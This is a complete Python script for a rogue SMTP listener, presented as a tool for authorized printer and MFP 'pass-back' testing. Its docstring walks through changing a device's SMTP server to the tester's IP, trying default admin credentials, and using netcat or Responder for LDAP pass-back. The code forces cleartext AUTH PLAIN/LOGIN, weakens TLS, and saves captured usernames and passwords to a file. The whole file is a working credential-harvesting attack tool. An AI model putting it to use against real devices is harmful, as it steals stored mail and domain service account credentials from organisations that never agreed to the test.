#!/usr/bin/env python3
"""
smtp_capture.py - Rogue SMTP listener that captures AUTH credentials.

Use it for SMTP pass-back testing (printers/MFPs, scanners, apps with an
"SMTP server" setting you can point at your box) during authorized engagements.

Supports:
  - AUTH PLAIN  (with or without initial response)
  - AUTH LOGIN  (with or without initial username)
  - HELO / EHLO, MAIL, RCPT, DATA, RSET, NOOP, QUIT  (so "Test" buttons succeed)
  - STARTTLS     (--starttls)  for clients that won't auth over plaintext
  - Implicit TLS (--implicit)  for port 465 / "SSL" settings
  - Multiple concurrent connections; runs until Ctrl-C
  - Logs creds to a file (default: smtp_creds.txt)

Examples:
  sudo python3 smtp_capture.py                       # port 25, plaintext
  sudo python3 smtp_capture.py -p 587 --starttls     # submission + STARTTLS
  sudo python3 smtp_capture.py -p 465 --implicit     # SMTPS

Options:
  -p/--port       Port to listen on (default 25)
  -l/--listen     Bind address (default 0.0.0.0)
  --starttls      Advertise STARTTLS (self-signed cert auto-generated)
  --implicit      TLS from first byte (SMTPS / 465 / "SSL" setting)
  --cert/--key    Use your own cert/key instead of the generated one
  -o/--outfile    Creds log file (default smtp_creds.txt)

------------------------------------------------------------------------------
MFP PASS-BACK WORKFLOW
------------------------------------------------------------------------------
 1. Log into the MFP web admin (try default creds). SCREENSHOT the current
    SMTP / scan-to-email settings so you can restore them exactly.
 2. Start this listener with the SAME port + security the device already uses:
       Port 25, no security   -> sudo python3 smtp_capture.py
       Port 587, STARTTLS/TLS -> sudo python3 smtp_capture.py -p 587 --starttls
       Port 465, SSL          -> sudo python3 smtp_capture.py -p 465 --implicit
 3. Change ONLY the SMTP server address to your IP. Do NOT touch the
    username/password fields.
 4. Click "Test Connection" / "Send Test Email", or run a scan-to-email job.
 5. Watch for "[+] CREDS CAPTURED" (also written to smtp_creds.txt).
 6. RESTORE the original SMTP server address and confirm it's saved.

Reading the log:
  - Connection + EHLO + AUTH       -> creds captured
  - Connection + MAIL FROM, no AUTH -> SMTP auth is disabled on the device;
                                      nothing to capture
  - Connection, empty user/pass    -> firmware cleared the stored password
                                      when the server field changed; pass-back
                                      not viable on this model
  - No connection at all           -> check firewall (ufw/iptables), port
                                      conflicts (ss -ltnp | grep :25), routing,
                                      or whether the device uses a hostname
  - "TLS handshake failed"         -> device may validate certs; try plaintext
                                      on 25 if the security setting can change

Gotchas:
  - POP-before-SMTP devices (some older Kyocera/Sharp/Konica) send creds to
    POP3/110, not SMTP; this script won't catch those.
  - Only PLAIN/LOGIN are advertised so clients fall back to cleartext-
    recoverable auth. If a device insists on NTLM, use Responder instead
    and crack the hash.
  - Also check the LDAP / address-book settings on the same device. LDAP
    pass-back (nc -lvnp 389 or Responder) often yields a domain service
    account in cleartext.
  - Message bodies are read and discarded, never written to disk, so client
    scan-to-email documents are not retained if a real job hits you before
    you restore the settings.
------------------------------------------------------------------------------
"""
import argparse
import base64
import datetime
import os
import socket
import ssl
import subprocess
import sys
import threading

BANNER_HOST = "mail.local"
lock = threading.Lock()


def log(msg):
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    with lock:
        print(f"[{ts}] {msg}", flush=True)


def save_creds(outfile, addr, mech, user, pw, extra=""):
    line = (f"{datetime.datetime.now().isoformat()}  {addr[0]}:{addr[1]}  "
            f"{mech}  user={user!r}  pass={pw!r}{extra}")
    with lock:
        print("\n" + "=" * 70)
        print(f"  [+] CREDS CAPTURED ({mech}) from {addr[0]}")
        print(f"      Username: {user}")
        print(f"      Password: {pw}")
        if extra:
            print(f"     {extra}")
        print("=" * 70 + "\n", flush=True)
        with open(outfile, "a") as fh:
            fh.write(line + "\n")


def b64d(s):
    """Decode a base64 SMTP AUTH value. If it isn't valid base64, or decodes
    to non-printable junk, assume the client sent cleartext and return it raw.
    Note: the PLAIN \\x00 separators are allowed through as 'printable'."""
    raw = s.strip()
    if raw in ("", "="):
        return ""
    padded = raw + "=" * (-len(raw) % 4)
    try:
        out = base64.b64decode(padded, validate=True).decode("utf-8")
        if all(ch.isprintable() or ch == "\x00" for ch in out):
            return out
    except Exception:
        pass
    return raw  # not base64 -> cleartext from a non-standard client


def ensure_cert(cert, key):
    if os.path.exists(cert) and os.path.exists(key):
        return
    log(f"Generating self-signed cert -> {cert} / {key}")
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
         "-keyout", key, "-out", cert, "-days", "365",
         "-subj", f"/CN={BANNER_HOST}"],
        check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def make_ctx(cert, key):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    # Old printers/embedded devices often only speak TLS 1.0/1.1 and weak ciphers
    try:
        ctx.minimum_version = ssl.TLSVersion.TLSv1
    except (ValueError, AttributeError):
        pass
    try:
        ctx.set_ciphers("ALL:@SECLEVEL=0")
    except ssl.SSLError:
        pass
    ctx.load_cert_chain(cert, key)
    return ctx


class Session:
    def __init__(self, conn, addr, args, ctx):
        self.conn, self.addr, self.args, self.ctx = conn, addr, args, ctx
        self.tls = args.implicit
        self.f = conn.makefile("rb")

    def send(self, line):
        log(f"{self.addr[0]} >> {line}")
        self.conn.sendall(line.encode() + b"\r\n")

    def readline(self):
        raw = self.f.readline(65536)
        if not raw:
            return None
        line = raw.rstrip(b"\r\n").decode("utf-8", errors="replace")
        log(f"{self.addr[0]} << {line}")
        return line

    def ehlo_lines(self):
        caps = [BANNER_HOST, "SIZE 52428800", "8BITMIME",
                "AUTH PLAIN LOGIN", "AUTH=PLAIN LOGIN"]  # AUTH= for old Outlook/devices
        if self.args.starttls and not self.tls:
            caps.append("STARTTLS")
        return caps

    def auth(self, arg):
        parts = arg.split(None, 1)
        if not parts:
            self.send("501 Syntax: AUTH mechanism")
            return
        mech = parts[0].upper()
        initial = parts[1] if len(parts) > 1 else None

        if mech == "PLAIN":
            if initial is None:
                self.send("334 ")
                initial = self.readline()
                if initial is None or initial.strip() == "*":
                    self.send("501 Auth aborted")
                    return
            decoded = b64d(initial)
            fields = decoded.split("\x00")
            if len(fields) == 3:
                authzid, user, pw = fields
            else:
                authzid, user, pw = "", decoded, ""
            extra = f"  authzid={authzid!r}" if authzid else ""
            extra += f"  raw={initial.strip()!r}"
            save_creds(self.args.outfile, self.addr, "AUTH PLAIN", user, pw, extra)
            self.send("235 2.7.0 Authentication successful")

        elif mech == "LOGIN":
            if initial is not None:
                raw_u = initial.strip()
                user = b64d(initial)
            else:
                self.send("334 VXNlcm5hbWU6")          # "Username:"
                line = self.readline()
                if line is None or line.strip() == "*":
                    self.send("501 Auth aborted")
                    return
                raw_u = line.strip()
                user = b64d(line)
            self.send("334 UGFzc3dvcmQ6")              # "Password:"
            line = self.readline()
            if line is None or line.strip() == "*":
                self.send("501 Auth aborted")
                return
            pw = b64d(line)
            save_creds(self.args.outfile, self.addr, "AUTH LOGIN", user, pw,
                       f"  raw_user={raw_u!r}  raw_pass={line.strip()!r}")
            self.send("235 2.7.0 Authentication successful")

        else:
            # Steer client back to a cleartext-recoverable mechanism
            self.send("504 5.5.4 Unrecognized authentication type")

    def data(self):
        self.send("354 End data with <CR><LF>.<CR><LF>")
        lines = 0
        while True:
            raw = self.f.readline(65536)
            if not raw:
                return False
            if raw.rstrip(b"\r\n") == b".":
                break
            lines += 1
        log(f"{self.addr[0]} -- received message body ({lines} lines)")
        self.send("250 2.0.0 OK: queued")
        return True

    def run(self):
        self.send(f"220 {BANNER_HOST} ESMTP Postfix")
        while True:
            line = self.readline()
            if line is None:
                break
            cmd, _, arg = line.partition(" ")
            cmd = cmd.upper()
            arg = arg.strip()

            if cmd == "EHLO":
                caps = self.ehlo_lines()
                for c in caps[:-1]:
                    self.send(f"250-{c}")
                self.send(f"250 {caps[-1]}")
            elif cmd == "HELO":
                self.send(f"250 {BANNER_HOST}")
            elif cmd == "STARTTLS" and self.args.starttls and not self.tls:
                self.send("220 2.0.0 Ready to start TLS")
                try:
                    self.conn = self.ctx.wrap_socket(self.conn, server_side=True)
                except ssl.SSLError as e:
                    log(f"{self.addr[0]} !! TLS handshake failed: {e}")
                    break
                self.f = self.conn.makefile("rb")
                self.tls = True
                log(f"{self.addr[0]} -- TLS established ({self.conn.version()})")
            elif cmd == "AUTH":
                self.auth(arg)
            elif cmd in ("MAIL", "RCPT", "RSET", "NOOP"):
                self.send("250 2.1.0 OK")
            elif cmd == "DATA":
                if not self.data():
                    break
            elif cmd == "QUIT":
                self.send("221 2.0.0 Bye")
                break
            else:
                self.send("502 5.5.2 Command not recognized")


def handle(conn, addr, args, ctx):
    log(f"[*] Connection from {addr[0]}:{addr[1]}")
    try:
        if args.implicit:
            conn = ctx.wrap_socket(conn, server_side=True)
            log(f"{addr[0]} -- TLS established ({conn.version()})")
        Session(conn, addr, args, ctx).run()
    except (ConnectionError, ssl.SSLError, OSError) as e:
        log(f"{addr[0]} !! {type(e).__name__}: {e}")
    finally:
        try:
            conn.close()
        except Exception:
            pass
        log(f"[*] {addr[0]}:{addr[1]} disconnected")


def main():
    p = argparse.ArgumentParser(description="Rogue SMTP server - captures AUTH creds")
    p.add_argument("-l", "--listen", default="0.0.0.0")
    p.add_argument("-p", "--port", type=int, default=25)
    p.add_argument("--starttls", action="store_true", help="Advertise/support STARTTLS")
    p.add_argument("--implicit", action="store_true", help="Implicit TLS (SMTPS, e.g. 465)")
    p.add_argument("--cert", default="smtp_cert.pem")
    p.add_argument("--key", default="smtp_key.pem")
    p.add_argument("-o", "--outfile", default="smtp_creds.txt")
    args = p.parse_args()

    ctx = None
    if args.starttls or args.implicit:
        ensure_cert(args.cert, args.key)
        ctx = make_ctx(args.cert, args.key)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind((args.listen, args.port))
    except PermissionError:
        sys.exit(f"[-] Can't bind port {args.port} - run with sudo")
    except OSError as e:
        sys.exit(f"[-] Bind failed: {e} (something else on port {args.port}? "
                 f"check: ss -ltnp | grep :{args.port})")
    s.listen(20)
    mode = "implicit TLS" if args.implicit else ("STARTTLS" if args.starttls else "plaintext")
    log(f"[*] Listening on {args.listen}:{args.port} ({mode}) - creds -> {args.outfile}")

    try:
        while True:
            conn, addr = s.accept()
            threading.Thread(target=handle, args=(conn, addr, args, ctx), daemon=True).start()
    except KeyboardInterrupt:
        log("[*] Shutting down")
    finally:
        s.close()


if __name__ == "__main__":
    main()
